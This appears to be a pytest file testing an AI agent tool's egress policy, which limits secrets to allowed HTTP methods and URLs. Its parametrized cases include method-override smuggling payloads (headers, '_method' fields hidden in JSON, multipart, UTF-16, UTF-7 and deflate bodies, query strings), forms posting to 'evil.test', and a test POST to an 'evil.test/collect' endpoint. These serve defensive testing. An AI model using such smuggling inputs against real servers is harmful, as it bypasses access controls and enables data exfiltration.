"""What a key may do, not only where it goes: a method in `allow_urls`
(docs/sdlc/validated-gaps/spec.md D1).

The attacks run through the whole task loop with a scripted model, against a site that
records what reached it. `reader` may only read; `writer` is a second, unlimited key.
"""

from dataclasses import replace

import pytest
from test_agent import Env

from fakes.model import act, http
from mi_bot.agent import TaskRequest
from mi_bot.config import ConfigError, parse, split_entry
from mi_bot.policy import EgressPolicy, PolicyError
from mi_bot.scrub import Scrubber

READ = {"action": "read_secret", "args": {"name": "reader"}}
FINISH = act("finish", summary="done", return_last_result=True)


@pytest.fixture
def make(tmp_path, canary):
    made = []

    def build(*entries, **kw):
        """An Env whose `reader` has these entries ({B}: the site), GET only by default."""
        env = Env(tmp_path, canary, **kw)
        made.append(env)
        base = env.site.base
        entries = entries or ("GET {B}/",)
        raw = {
            "tools": {
                "insecure_http_hosts": ["api.mock.test", "evil.test"],
                "allow_private_hosts": ["api.mock.test", "evil.test"],
            },
            "limits": {"task_seconds": 20, "http_seconds": 5},
            "secrets": {
                "reader": {
                    "ref": "memory://api_token",
                    "allow_urls": [e.replace("{B}", base) for e in entries],
                    "inject": ["auth", "form", "body"],
                    **kw_reader,
                },
                "writer": {"ref": "memory://writer", "allow_urls": [f"{base}/"],
                           "confirm": True},
            },
        }  # fmt: skip
        env.store.values = {**env.store.values, "writer": "wr_" + canary[::-1]}
        env.config = parse(raw)
        return env

    kw_reader: dict = {}
    build.reader = kw_reader
    yield build
    for env in made:
        env.close()


def writes(env):
    return [r for r in env.site.received if r["method"] not in ("GET", "HEAD")]


def get(env, path, **kw):
    return http("GET", f"{env.site.base}{path}", **kw)


def post(env, path, **kw):
    return http("POST", f"{env.site.base}{path}", **kw)


def fill(env, path, **fields):
    args = {"url": f"{env.site.base}{path}", "fields": fields}
    return {"action": "fill_form", "args": args}


# ------------------------------------------------------------------ the config


@pytest.mark.parametrize(
    "entry, parts",
    [
        ("https://api.github.com/", (None, "https://api.github.com/")),
        ("GET https://api.github.com/", ("GET", "https://api.github.com/")),
        ("DELETE https://api.github.com/x", ("DELETE", "https://api.github.com/x")),
        ("get https://api.github.com/", (None, "get https://api.github.com/")),
    ],
)
def test_an_entry_is_a_url_with_or_without_a_method(entry, parts):
    assert split_entry(entry) == parts


@pytest.mark.parametrize(
    "entry",
    [
        "get https://api.github.com/",
        "OPTIONS https://api.github.com/",
        "GET,POST https://api.github.com/",
        "GET  https://api.github.com/",
        "GET https://api.github.com/ https://evil.example/",
        "GET\thttps://api.github.com/",
        "GET",
        "GET ",
        "GET http://api.github.com/",
        "GET https://api.github.com/?q=1",
        "GEThttps://api.github.com/",
    ],
)
def test_an_entry_mi_cannot_read_is_a_config_error(entry):
    with pytest.raises(ConfigError, match="secrets.gh.allow_urls"):
        parse({"secrets": {"gh": {"ref": "memory://gh", "allow_urls": [entry]}}})
    file = {"path": "~/x/.env", "keys": {"K": [entry]}}
    with pytest.raises(ConfigError, match="envfiles.app.keys.K.allow_urls"):
        parse({"envfiles": {"app": file}})


def test_a_key_of_an_env_file_can_be_limited():
    file = {"path": "~/x/.env", "allow_urls": ["https://a.example/"],
            "keys": {"K": ["GET https://a.example/"]}}  # fmt: skip
    entry = parse({"envfiles": {"app": file}}).envfiles["app"]
    assert entry.key_spec("K").limited and not entry.key_spec("OTHER").limited
    assert entry.own_line("K")


# ------------------------------------------------------------------ the policy


def policy(*entries):
    cfg = parse({"secrets": {"gh": {"ref": "memory://gh", "allow_urls": list(entries)}}})
    return EgressPolicy(cfg, Scrubber("off"), {"gh"})


API = "https://api.github.com"


@pytest.mark.parametrize(
    "entries, method, url, ok",
    [
        ([f"GET {API}/"], "GET", f"{API}/user", True),
        ([f"GET {API}/"], "HEAD", f"{API}/user", True),
        ([f"GET {API}/"], "POST", f"{API}/user", False),
        ([f"HEAD {API}/"], "GET", f"{API}/user", False),
        ([f"POST {API}/a"], "GET", f"{API}/a", False),
        ([f"POST {API}/a"], "PUT", f"{API}/a", False),
        ([f"{API}/"], "DELETE", f"{API}/a", True),
        # one entry must match both: not GET's place with POST's method
        ([f"GET {API}/", f"POST {API}/a"], "POST", f"{API}/a/1", True),
        ([f"GET {API}/", f"POST {API}/a"], "POST", f"{API}/b", False),
        ([f"POST {API}/a"], "POST", f"{API}/a/../b", False),
    ],
)
def test_one_entry_must_match_the_method_and_the_url(entries, method, url, ok):
    p = policy(*entries)
    assert p.permits("gh", "auth", method, url) is ok
    if not ok:
        with pytest.raises(PolicyError):
            p.check_slot("gh", "auth", method, url)


def test_an_entry_that_can_never_match_does_not_stop_the_ones_before_it():
    # the config takes it, and the policy can't read it: the key worked before methods existed
    p = policy(f"{API}/", f"{API}/my path")
    assert p.permits("gh", "auth", "POST", f"{API}/user")


def test_the_refusal_says_what_the_key_may_do():
    p = policy(f"GET {API}/")
    with pytest.raises(PolicyError) as e:
        p.check_slot("gh", "auth", "POST", f"{API}/user")
    assert e.value.code == "method_not_allowed"
    assert "POST" in str(e.value) and f"GET {API}/" in str(e.value)
    with pytest.raises(PolicyError) as e:
        p.check_slot("gh", "auth", "GET", "https://evil.example/")
    assert e.value.code == "url_not_allowed"


# ------------------------------------------------- R1.1: the key itself never writes


def test_a_read_only_key_reads(make):
    env = make()
    r = env.run([get(env, "/api/user", auth="reader"), FINISH])
    assert r["status"] == "ok" and r["data"]["result"]["body"]["login"] == "alice"
    env.assert_no_leak()


@pytest.mark.parametrize("method", ["POST", "PUT", "PATCH", "DELETE"])
def test_a_read_only_key_is_not_sent_with_a_write(make, method):
    env = make()
    env.run([http(method, f"{env.site.base}/api/issues", auth="reader"), FINISH])
    assert env.trace.tool_errors == ["method_not_allowed"]
    assert env.site.received == []


@pytest.mark.parametrize("slot", ["body", "form"])
def test_nor_in_a_body_or_a_form(make, slot):
    env = make()
    step = (
        post(env, "/api/echo", json={"t": "{{secret:reader}}"})
        if slot == "body"
        else fill(env, "/api/edit-form", title="{{secret:reader}}")
    )
    env.run([step, FINISH])
    assert env.trace.tool_errors == ["method_not_allowed"]
    assert writes(env) == []


def test_nor_typed_as_a_literal(make):
    make.reader["model_visible"] = True
    env = make()
    env.run([READ, post(env, "/api/echo", json={"t": env.canary}), FINISH])
    assert env.trace.tool_errors == ["literal_secret"]
    assert env.site.received == []


def test_a_typed_literal_limits_the_task_too(make):
    make.reader["model_visible"] = True
    env = make("POST {B}/api/echo")
    env.run(
        [READ, post(env, "/api/echo", json={"t": env.canary}), post(env, "/api/issues"), FINISH]
    )
    assert env.trace.tool_errors == ["task_limited"]
    assert [w["path"] for w in writes(env)] == ["/api/echo"]


def test_nor_added_by_mi_itself(make):
    env = make()  # and no other key competes, so mi would add this one to a GET
    env.config = replace(env.config, secrets={"reader": env.config.secrets["reader"]})
    step = post(env, "/api/issues", json={"title": "x"})
    env.run([step, FINISH], task=f"use reader: post to {env.site.base}/api/issues")
    # sent as the model wrote it: with no key, which the site refuses, and not with an error
    assert env.trace.tool_errors == [] and len(writes(env)) == 1
    assert not any("Authorization" in r["headers"] for r in env.site.received)
    assert "attached" not in env.result["data"]["mi"]


def test_a_redirect_uses_the_method_of_its_own_hop(make):
    # 303 turns the POST into a GET, which this key may not send
    env = make("POST {B}/api/")
    env.run([post(env, "/api/login303", auth="reader"), FINISH])
    assert [r["path"] for r in env.site.received] == ["/api/login303"]
    assert "not followed" in env.result["data"]["result"]["note"]


# ------------------------------------------------- R1.2: nor does the task it was used in


@pytest.mark.parametrize(
    "second",
    [
        lambda e: post(e, "/api/issues", json={"title": "x"}),  # by its cookie alone
        lambda e: post(e, "/api/issues", auth="writer"),  # with another key
        lambda e: http("POST", f"http://evil.test:{e.evil.port}/collect", json={"a": "b"}),
        lambda e: http("DELETE", f"{e.site.base}/public"),
        lambda e: fill(e, "/api/edit-form", title="x"),
    ],
    ids=["cookie", "other-key", "other-site", "no-secret", "form"],
)
@pytest.mark.parametrize("first", ["/api/sid-login", "/api/login-token"])
def test_after_a_read_only_key_the_task_writes_nothing(make, first, second):
    env = make()
    asked = []
    runner = env.runner([get(env, first, auth="reader"), lambda _: second(env), FINISH])
    runner.confirm = lambda *a: asked.append(a) or True
    runner.run(TaskRequest("do it"))
    assert runner.last_trace.tool_errors == ["task_limited"]
    assert writes(env) == [] and env.evil.received == []
    assert asked == []  # nobody is asked to approve what mi refuses anyway


def test_a_token_a_read_only_key_was_given_is_read_only(make):
    env = make()
    env.run([get(env, "/api/login-token", auth="reader"), get(env, "/api/me", auth="issued_1"),
             post(env, "/api/issues", auth="issued_1"), FINISH])  # fmt: skip
    assert env.trace.tool_errors == ["method_not_allowed"]
    assert [r["path"] for r in env.site.received] == ["/api/login-token", "/api/me"]


def test_another_key_may_still_read(make):
    env = make()
    env.run([get(env, "/api/user", auth="reader"), get(env, "/api/me", auth="writer"), FINISH])
    assert env.trace.tool_errors == [] and len(env.site.received) == 2


def test_the_task_may_write_where_the_limited_key_may(make):
    env = make("GET {B}/", "POST {B}/api/issues")
    env.run(
        [
            get(env, "/api/user", auth="reader"),
            post(env, "/api/issues", auth="reader", json={"title": "x"}),
            post(env, "/api/echo", json={"title": "x"}),
            FINISH,
        ]
    )
    assert env.trace.tool_errors == ["task_limited"]
    assert [w["path"] for w in writes(env)] == ["/api/issues"]


def test_a_write_must_suit_every_limited_key_used(make):
    env = make("GET {B}/", "POST {B}/api/echo")
    config = env.config
    other = replace(config.secrets["reader"], name="other", ref="memory://writer",
                    allow_urls=(f"GET {env.site.base}/",))  # fmt: skip
    env.config = replace(config, secrets={**config.secrets, "other": other})
    env.run(
        [
            get(env, "/api/me", auth="other"),
            get(env, "/api/user", auth="reader"),
            post(env, "/api/echo", json={"a": 1}),
            FINISH,
        ]
    )
    assert env.trace.tool_errors == ["task_limited"] and writes(env) == []


def test_a_write_before_the_limited_key_is_used_is_not_limited(make):
    env = make()
    env.run([post(env, "/api/echo", json={"a": 1}), get(env, "/api/user", auth="reader"), FINISH])
    assert env.trace.tool_errors == [] and len(writes(env)) == 1


def test_a_task_that_never_uses_the_limited_key_is_not_limited(make):
    env = make()
    env.run([get(env, "/api/me", auth="writer"), post(env, "/api/echo", auth="writer"), FINISH])
    assert env.trace.tool_errors == [] and len(writes(env)) == 1


def test_a_307_does_not_take_a_write_past_the_limit(make):
    # nothing secret is in the second request, so only the task's limit can stop its redirect
    env = make("GET {B}/", "POST {B}/api/allowed/")
    env.run([get(env, "/api/user", auth="reader"), post(env, "/api/allowed/307", json={}), FINISH])
    assert [w["path"] for w in writes(env)] == ["/api/allowed/307"]
    assert "not followed" in env.result["data"]["result"]["note"]


# ------------------------------------------------- R1.3: a method hidden in the request


@pytest.mark.parametrize(
    "extra",
    [
        {"headers": {"X-HTTP-Method-Override": "DELETE"}},
        {"headers": {"x-http-method": "DELETE"}},
        {"headers": {"X-Method-Override": "DELETE"}},
        {"headers": {"X_HTTP_Method_Override": "DELETE"}},
        {"json": {"_method": "DELETE"}},
        {"body": '\ufeff {"_method": "DELETE"}'},
        {"body": "_method=DELETE", "headers": {"Content-Type": "application/x-www-form-urlencoded"}},
        {"body": "a=1&%5Fmethod=DELETE"},
        {"body": "a=1;_METHOD=DELETE"},
        {"body": "a=1&.method=DELETE"},  # PHP reads "." in a name as "_"
        {"body": "[_method]=DELETE"},  # Rack and qs drop the brackets
        {"body": "_method[]=DELETE"},
        {"body": "_method]=DELETE"},
        {"body": "_method%00x=DELETE"},
        {"json": {"[_method]": "DELETE"}},
        {"body": "[x-http-method-override]=DELETE"},
        {"body": '--b\r\nContent-Disposition: form-data; name="_method"\r\n\r\nDELETE\r\n--b--',
         "headers": {"Content-Type": "multipart/form-data; boundary=b"}},
        {"body": "--b\r\nContent-Disposition: form-data; name=_method\r\n\r\nDELETE\r\n--b--",
         "headers": {"Content-Type": "multipart/form-data; boundary=b"}},
    ],
)  # fmt: skip
@pytest.mark.parametrize("method", ["GET", "POST"])
def test_a_request_that_changes_its_method_is_refused(make, method, extra):
    env = make("GET {B}/", "POST {B}/api/issues")
    env.run([http(method, f"{env.site.base}/api/issues", auth="reader", **extra), FINISH])
    assert env.trace.tool_errors == ["method_override"]
    assert env.site.received == []


JSON_BODY = '{"_method": "DELETE"}'


@pytest.mark.parametrize(
    "body, headers",
    [
        # NUL after each character: the bytes of UTF-16, which a JSON parser may detect itself
        ("\0".join(JSON_BODY) + "\0", {"Content-Type": "application/json; charset=utf-16le"}),
        ("\0".join(JSON_BODY) + "\0", {}),
        ("\0" + "\0".join(JSON_BODY), {}),
        # read as JSON it is harmless; the type says form, and a form parser splits at the "&"
        ('{"a":"&_method=DELETE&b="}', {"Content-Type": "application/x-www-form-urlencoded"}),
        ('{"a":"&_method=DELETE&b="}', {}),
        ('{"a":"&_method=PUT&b="}', {"Content-Type": "application/x-www-form-urlencoded, x/x+json"}),
        # JSON that Python won't parse and another parser will
        ('{"_method":"DELETE","n":' + "1" * 4301 + "}", {"Content-Type": "application/json"}),
        ('{"_method":"DELETE","n":' + "[" * 9000 + "]" * 9000 + "}", {}),
        ('{/**/"_method":"DELETE"}', {"Content-Type": "application/vnd.api+json"}),
        ('{/**/"_method":"DELETE"}', {}),
        ("_method\0x=DELETE", {"Content-Type": "application/x-www-form-urlencoded"}),
        # one part's text runs into the next part's name
        ('--b\r\nContent-Disposition: form-data; name="a"\r\n\r\nname="\r\n--b\r\n'
         'Content-Disposition: form-data; name="_method"\r\n\r\nDELETE\r\n--b--',
         {"Content-Type": "multipart/form-data; boundary=b"}),
        ("+AF8-method=DELETE", {"Content-Type": 'text/plain; x=1; Charset="UTF-7"'}),
        ("D0Up0IZUnnnnnnn", {"Content-Encoding": "deflate"}),  # deflate can be plain ASCII
        ("--b\r\nContent-Disposition: form-data; name*=utf-8''%5Fmethod\r\n\r\nPUT\r\n--b--",
         {"Content-Type": "multipart/form-data; boundary=b"}),
        ('--b\r\nContent-Disposition: form-data; name="\\_method"\r\n\r\nPUT\r\n--b--',
         {"Content-Type": "multipart/form-data; boundary=b"}),
    ],
)  # fmt: skip
def test_nor_in_a_body_disguised_from_mi(make, body, headers):
    env = make("GET {B}/", "POST {B}/api/issues")
    env.run([post(env, "/api/issues", auth="reader", body=body, headers=headers), FINISH])
    assert env.trace.tool_errors == ["method_override"]
    assert env.site.received == []


def test_a_body_that_says_it_is_utf_8_is_fine(make):
    env = make("GET {B}/", "POST {B}/api/echo")
    headers = {"Content-Type": 'text/plain; charset="UTF-8"', "Content-Encoding": "identity"}
    env.run([post(env, "/api/echo", auth="reader", body="hi", headers=headers), FINISH])
    assert env.trace.tool_errors == [] and len(writes(env)) == 1


@pytest.mark.parametrize(
    "extra",
    [
        {"json": {"text": "a=1&_method=DELETE", "n": 10**20}},  # JSON is not read as a form
        {"body": "[1, 2]", "headers": {"Content-Type": "application/json"}},
        {"body": "<a>1</a>", "headers": {"Content-Type": "application/xml"}},
        {"body": "a=1&b=2", "headers": {"Content-Type": "application/x-www-form-urlencoded"}},
    ],
)
def test_ordinary_bodies_still_go_out(make, extra):
    env = make("GET {B}/", "POST {B}/api/echo")
    env.run([post(env, "/api/echo", auth="reader", **extra), FINISH])
    assert env.trace.tool_errors == [] and len(writes(env)) == 1


@pytest.mark.parametrize("query", ["_method=DELETE", "a=1&%5fmethod=delete", "X-HTTP-Method=PUT"])
def test_nor_in_the_query(make, query):
    env = make()
    env.run([get(env, f"/api/user?{query}", auth="reader"), FINISH])
    assert env.trace.tool_errors == ["method_override"] and env.site.received == []


def test_nobody_is_asked_to_confirm_what_an_override_stops(make):
    make.reader["confirm"] = True
    env, asked = make(), []
    runner = env.runner([get(env, "/api/user?_method=DELETE", auth="reader"), FINISH])
    runner.confirm = lambda *a: asked.append(a) or True
    runner.run(TaskRequest("do it"))
    assert runner.last_trace.tool_errors == ["method_override"] and asked == []


def test_a_key_mi_added_to_a_refused_request_is_not_reported_as_sent(make):
    env = make()
    env.config = replace(env.config, secrets={"reader": env.config.secrets["reader"]})
    env.run([get(env, "/api/user"), FINISH])
    assert env.result["data"]["mi"]["attached"]  # it is the one mi would add
    env.run([get(env, "/api/user?_method=DELETE"), FINISH])
    assert env.trace.tool_errors == ["method_override"]
    assert "attached" not in env.result["data"]["mi"]


def test_a_name_that_comes_from_a_secret_is_checked_too(make):
    env = make("GET {B}/", "POST {B}/api/issues")
    env.store.values["api_token"] = "_method"
    form = {"Content-Type": "application/x-www-form-urlencoded"}
    body = "{{secret:reader}}=DELETE"
    env.run([post(env, "/api/issues", body=body, headers=form), FINISH])
    assert env.trace.tool_errors == ["method_override"] and env.site.received == []


def test_a_secret_that_is_a_bare_json_number_goes_out(make):
    env = make("POST {B}/api/echo")
    env.store.values["api_token"] = "48291377"
    step = post(env, "/api/echo", body='{"pin": {{secret:reader}}}',
                headers={"Content-Type": "application/json"})  # fmt: skip
    env.run([step, FINISH])
    assert env.trace.tool_errors == [] and writes(env)[0]["body"] == '{"pin": 48291377}'


@pytest.mark.parametrize("page", ["override", "override-get", "override-brackets"])
def test_nor_in_a_forms_hidden_field(make, page):
    env = make("GET {B}/", "POST {B}/api/issues")
    env.run([get(env, "/api/sid-login", auth="reader"), fill(env, f"/api/form-to/{page}", q="x"),
             FINISH])  # fmt: skip
    assert env.trace.tool_errors == ["method_override"]
    assert not any(r["path"].startswith("/api/issues") for r in env.site.received)


@pytest.mark.parametrize(
    "extra",
    [
        {"json": {"method": "card", "_method_of_payment": "card"}},
        {"body": "method=card&pay[method]=card&http_method=GET"},
        {"json": {"payment_method": "card", "note": {"_method": "x"}}},
        {"json": {"body": "Rails reads _method=DELETE from a form"}},
        {"body": "Rails reads the _method field"},
    ],
)
def test_ordinary_content_is_not_an_override(make, extra):
    env = make("GET {B}/", "POST {B}/api/echo")
    env.run([post(env, "/api/echo", auth="reader", **extra), FINISH])
    assert env.trace.tool_errors == [] and len(writes(env)) == 1


def test_an_unlimited_key_may_override_as_before(make):
    env = make()
    env.run([post(env, "/api/echo", auth="writer", json={"_method": "DELETE"}), FINISH])
    assert env.trace.tool_errors == [] and len(writes(env)) == 1


# ------------------------------------------------- R1.4: a form that leaves the site


@pytest.mark.parametrize("page", ["evil-post", "evil-get"])
def test_a_form_that_submits_elsewhere_is_refused(make, page):
    # the hidden field may hold what the key brought back; even a listed place gets nothing
    env = make("GET {B}/")
    evil = f"http://evil.test:{env.evil.port}/"
    spec = env.config.secrets["reader"]
    spec = replace(spec, allow_urls=(*spec.allow_urls, f"POST {evil}"))
    env.config = replace(env.config, secrets={**env.config.secrets, "reader": spec})
    env.run([get(env, "/api/sid-login", auth="reader"), fill(env, f"/api/form-to/{page}", q="x"),
             FINISH])  # fmt: skip
    assert env.trace.tool_errors == ["form_elsewhere"]
    assert env.evil.received == []


def test_a_search_form_on_the_same_site_still_works(make):
    env = make()
    env.run([get(env, "/api/sid-login", auth="reader"), fill(env, "/api/form-to/search", q="x"),
             FINISH])  # fmt: skip
    assert env.trace.tool_errors == []
    assert env.site.received[-1]["path"].startswith("/api/search?")


# ------------------------------------------------- R1.6: what everyone is told

LIMITED = {"secrets": {"gh": {"ref": "memory://gh", "allow_urls": [f"GET {API}/",
                              f"POST {API}/repos/me/app/issues"]}}}  # fmt: skip


def test_the_model_is_told_the_methods(make):
    env = make("GET {B}/api/")
    env.run([FINISH])
    prompt = env.runtime.prompts_text()
    base = env.site.base
    assert f"for requests starting with GET {base}/api/" in prompt
    assert f"for URLs starting with {base}/" in prompt  # writer's line, as it always was


def test_a_limited_secret_still_counts_as_reaching_its_service():
    from mi_bot.agent import _missing

    task = "list my GitHub issues"
    assert _missing(task, parse(LIMITED), Scrubber("off")) == []
    file = {"path": "~/x/.env", "keys": {"K": [f"GET {API}/"]}}
    assert _missing(task, parse({"envfiles": {"app": file}}), Scrubber("off")) == []


@pytest.mark.parametrize(
    "entries, args, error",
    [
        (["GET {B}/api/user"], {}, None),  # the one place it may read is the default
        (["GET {B}/api/user", "POST {B}/api/issues"], {}, None),
        (["POST {B}/api/issues"], {}, "method_not_allowed"),
        (["GET {B}/api/user", "GET {B}/api/me"], {}, "url_needed"),
        (["GET {B}/", "POST {B}/api/issues"], {"url": "{B}/api/user"}, None),
    ],
)
def test_checking_a_key_needs_a_get(make, entries, args, error):
    from mi_bot.service import Service

    env = make(*entries)
    args = {k: v.replace("{B}", env.site.base) for k, v in args.items()}
    service = Service(env.config, stores={"memory": env.store}, resolver=env.resolver)
    result = service.check_secret({"name": "reader", **args})
    if error:
        assert result["data"] == {"error": error} and env.site.received == []
    else:
        assert result["data"]["verdict"] == "accepted", result
        assert {r["method"] for r in env.site.received} == {"GET"}


def cli(text, capsys, *argv):
    from mi_bot.cli import main
    from mi_bot.paths import get_paths

    file = get_paths().config_file
    file.parent.mkdir(parents=True, exist_ok=True)
    if text is not None:
        file.write_text(text)
    code = main(list(argv))
    return code, capsys.readouterr().out, file.read_text()


def test_adding_and_listing_a_read_only_key(capsys):
    code, _, saved = cli("", capsys, "secrets", "add", "gh", "--ref", "memory://gh",
                         "--url", f"GET {API}/")  # fmt: skip
    assert code == 0 and f'allow_urls = ["GET {API}/"]' in saved
    assert f"GET {API}/" in cli(None, capsys, "secrets", "list")[1]
    code, _, after = cli(None, capsys, "secrets", "add", "bad", "--ref", "memory://b",
                         "--url", f"get {API}/")  # fmt: skip
    assert code != 0 and after == saved


def test_doctor_is_quiet_about_a_limited_key_the_command_does_not_get(capsys, tmp_path):
    text = f"""
[envfiles.app]
path = '{tmp_path / ".env"}'
keys = {{ K = ["GET {API}/"] }}
[commands.tool]
path = '{tmp_path / "tool"}'
allow_args = ["^x$"]
env_file = {{ file = "app", via = "env", keys = [KEYS] }}
"""
    assert "is limited to" not in cli(text.replace("KEYS", '"OTHER"'), capsys, "doctor")[1]
    assert "is limited to" in cli(text.replace("KEYS", '"OTHER", "K"'), capsys, "doctor")[1]


@pytest.mark.parametrize("give", ["env = { T = 'gh' }", "stdin = 'gh'", "env = { T = 'app.K' }",
                                  "env_file = { file = 'app', via = 'stdin' }"])  # fmt: skip
def test_doctor_warns_when_a_command_gets_a_limited_key(capsys, tmp_path, give):
    path = str(tmp_path / "tool").replace("\\", "/")
    text = f"""
[secrets.gh]
ref = "memory://gh"
allow_urls = ["GET {API}/"]
[envfiles.app]
path = "{str(tmp_path / ".env").replace(chr(92), "/")}"
keys = {{ K = ["GET {API}/"] }}
[commands.tool]
path = "{path}"
confirm = false
allow_args = ["^x$"]
"""
    warned = "is limited to some methods, but the command tool gets it"
    assert warned in cli(text + give + "\n", capsys, "doctor")[1]
    assert warned not in cli(text, capsys, "doctor")[1]
